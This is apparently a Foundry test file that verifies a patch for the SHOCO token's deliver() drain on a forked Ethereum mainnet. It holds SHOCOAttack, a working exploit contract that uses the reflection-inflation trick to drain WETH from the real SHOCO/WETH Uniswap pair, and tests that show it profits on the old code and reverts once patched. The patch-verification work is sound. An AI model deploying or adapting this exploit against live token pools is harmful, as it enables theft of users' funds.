// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";
import "./../interface.sol";

// Patch test for the SHOCO deliver() drain (test/SHOCO_exp.sol).
// The patched Shoco runtime (patch/src/Shoco.sol: `deliver()` gets the
// contract's own `onlyOwner()` modifier) is built by
// scripts/build-poc-patch.mjs into patch/runtime/<address>.hex and etched over
// the deployed token at 0x31A4...E9C6, the same bytes the Playground runs.

interface IShoco is IERC20 {
    function deliver(uint256 amount) external;
    function tokenFromReflection(uint256 rAmount) external view returns (uint256);
    function totalFees() external view returns (uint256);
    function owner() external view returns (address);
}

// The PoC's inline attack (SHOCO_exp.sol testExploit), moved into a contract so
// the whole sequence runs in one call and reverts as a unit on the patched code.
contract SHOCOAttack {
    IUniswapV2Pair constant shoco_weth = IUniswapV2Pair(0x806b6C6819b1f62Ca4B66658b669f0A98e385D18);
    IShoco constant shoco = IShoco(0x31A4F372AA891B46bA44dC64Be1d8947c889E9c6);
    IERC20 constant weth = IERC20(0xC02aaA39b223FE8D0A0e5C4F27eAD9083C756Cc2);

    function getAmountOut(uint256 amountIn, uint256 reserveIn, uint256 reserveOut) internal pure returns (uint256) {
        uint256 amountInWithFee = amountIn * 997;
        return (amountInWithFee * reserveOut) / ((reserveIn * 1000) + amountInWithFee);
    }

    function getAmountIn(uint256 amountOut, uint256 reserveIn, uint256 reserveOut) internal pure returns (uint256) {
        return (reserveIn * amountOut * 1000) / ((reserveOut - amountOut) * 997) + 1;
    }

    // shocoAmountOut is derived by the test exactly as the PoC does
    // (tokenFromReflection(_rTotal - _rOwned[excluded]) - 0.1 SHOCO).
    function run(uint256 shocoAmountOut) external returns (uint256 wethAmountIn, uint256 wethAmountOut) {
        (uint256 reserve0, uint256 reserve1,) = shoco_weth.getReserves();
        wethAmountIn = getAmountIn(shocoAmountOut, reserve1, reserve0);
        weth.transfer(address(shoco_weth), wethAmountIn);
        shoco_weth.swap(shocoAmountOut, 0, address(this), "");

        shoco.deliver(shoco.balanceOf(address(this)) * 99_999 / 100_000);

        (reserve0, reserve1,) = shoco_weth.getReserves();
        wethAmountOut = getAmountOut(shoco.balanceOf(address(shoco_weth)) - reserve0, reserve0, reserve1);
        shoco_weth.swap(0, wethAmountOut, address(this), "");
    }
}

contract SHOCOPatchTest is Test {
    IUniswapV2Pair shoco_weth = IUniswapV2Pair(0x806b6C6819b1f62Ca4B66658b669f0A98e385D18);
    IShoco shoco = IShoco(0x31A4F372AA891B46bA44dC64Be1d8947c889E9c6);
    IERC20 weth = IERC20(0xC02aaA39b223FE8D0A0e5C4F27eAD9083C756Cc2);
    address constant EXCLUDED = 0xCb23667bb22D8c16e742d3Cce6CD01642bAaCc1a;

    string constant PATCHED_RUNTIME = "patch/runtime/0x31a4f372aa891b46ba44dc64be1d8947c889e9c6.hex";

    SHOCOAttack attack;

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8545");
        vm.rollFork(16_440_978);
        attack = new SHOCOAttack{salt: bytes32(uint256(0x5)) }();
        deal(address(weth), address(attack), 2000 ether);
    }

    function _applyPatch() internal {
        vm.etch(address(shoco), vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    function _shocoAmountOut() internal view returns (uint256) {
        uint256 rTotal = uint256(vm.load(address(shoco), bytes32(uint256(14))));
        uint256 rExcluded = uint256(vm.load(address(shoco), keccak256(abi.encode(EXCLUDED, uint256(3)))));
        return shoco.tokenFromReflection(rTotal - rExcluded) - 0.1 * 10 ** 9;
    }

    function test_vulnerable_drainsPairWeth() public {
        uint256 pairWethBefore = weth.balanceOf(address(shoco_weth));
        (uint256 wethIn, uint256 wethOut) = attack.run(_shocoAmountOut());
        emit log_named_decimal_uint("pair WETH before", pairWethBefore, 18);
        emit log_named_decimal_uint("WETH in", wethIn, 18);
        emit log_named_decimal_uint("WETH out", wethOut, 18);
        emit log_named_decimal_uint("attack profit", wethOut - wethIn, 18);
        emit log_named_decimal_uint("pair WETH after", weth.balanceOf(address(shoco_weth)), 18);
        assertGt(wethOut, wethIn);
        assertEq(weth.balanceOf(address(attack)), 2000 ether + wethOut - wethIn);
        assertGt(wethOut - wethIn, 4.3 ether);
        assertLt(weth.balanceOf(address(shoco_weth)), 0.001 ether);
    }

    function test_patched_exploitBlocked() public {
        _applyPatch();
        uint256 amountOut = _shocoAmountOut();
        uint256 pairWethBefore = weth.balanceOf(address(shoco_weth));
        uint256 pairShocoBefore = shoco.balanceOf(address(shoco_weth));
        (uint112 r0Before, uint112 r1Before,) = shoco_weth.getReserves();
        assertTrue(shoco.owner() != address(attack));

        vm.expectRevert(bytes("Ownable: caller is not the owner"));
        attack.run(amountOut);

        (uint112 r0After, uint112 r1After,) = shoco_weth.getReserves();
        emit log_named_decimal_uint("pair WETH after", weth.balanceOf(address(shoco_weth)), 18);
        emit log_named_decimal_uint("attacker WETH after", weth.balanceOf(address(attack)), 18);
        assertEq(weth.balanceOf(address(shoco_weth)), pairWethBefore);
        assertEq(shoco.balanceOf(address(shoco_weth)), pairShocoBefore);
        assertEq(r0After, r0Before);
        assertEq(r1After, r1Before);
        assertEq(weth.balanceOf(address(attack)), 2000 ether);
        assertEq(shoco.balanceOf(address(attack)), 0);
    }

    // An honest buyer can still buy SHOCO from the pair through the patched token
    // (the transfer path is unchanged): 1% reflection tax, reserves in sync with balanceOf.
    function test_patched_honestBuyStillWorks() public {
        _applyPatch();
        address buyer = makeAddr("buyer");
        deal(address(weth), buyer, 1 ether);
        (uint112 r0, uint112 r1,) = shoco_weth.getReserves();
        uint256 out = (1 ether * 997 * uint256(r0)) / (uint256(r1) * 1000 + 1 ether * 997);

        vm.startPrank(buyer);
        weth.transfer(address(shoco_weth), 1 ether);
        shoco_weth.swap(out, 0, buyer, "");
        vm.stopPrank();

        uint256 got = shoco.balanceOf(buyer);
        emit log_named_decimal_uint("SHOCO bought", out, 9);
        emit log_named_decimal_uint("SHOCO received", got, 9);
        // 1% tax is reflected to holders (the buyer gets back its own share of it)
        assertGe(got, out * 99 / 100);
        assertLt(got, out);
        (uint112 r0After,,) = shoco_weth.getReserves();
        assertEq(uint256(r0After), shoco.balanceOf(address(shoco_weth)));
    }

    // deliver() itself still works for the owner: the caller's tokens are
    // redistributed to the other holders. (Ownership is renounced at this block,
    // so the test makes an honest holder the owner by writing Ownable._owner, slot 0.)
    function test_patched_ownerCanStillDeliver() public {
        _applyPatch();
        assertEq(shoco.owner(), address(0));
        address holder = makeAddr("holder");
        deal(address(weth), holder, 1 ether);
        (uint112 r0, uint112 r1,) = shoco_weth.getReserves();
        uint256 out = (1 ether * 997 * uint256(r0)) / (uint256(r1) * 1000 + 1 ether * 997);
        vm.startPrank(holder);
        weth.transfer(address(shoco_weth), 1 ether);
        shoco_weth.swap(out, 0, holder, "");
        vm.stopPrank();

        vm.store(address(shoco), bytes32(uint256(0)), bytes32(uint256(uint160(holder))));
        assertEq(shoco.owner(), holder);

        uint256 bal = shoco.balanceOf(holder);
        uint256 pairBefore = shoco.balanceOf(address(shoco_weth));
        uint256 feesBefore = shoco.totalFees();
        vm.prank(holder);
        shoco.deliver(bal / 2);

        emit log_named_decimal_uint("holder SHOCO before", bal, 9);
        emit log_named_decimal_uint("holder SHOCO after", shoco.balanceOf(holder), 9);
        emit log_named_decimal_uint("pair SHOCO gain", shoco.balanceOf(address(shoco_weth)) - pairBefore, 9);
        assertEq(shoco.totalFees(), feesBefore + bal / 2);
        assertLt(shoco.balanceOf(holder), bal);
        assertGt(shoco.balanceOf(address(shoco_weth)), pairBefore);
    }
}
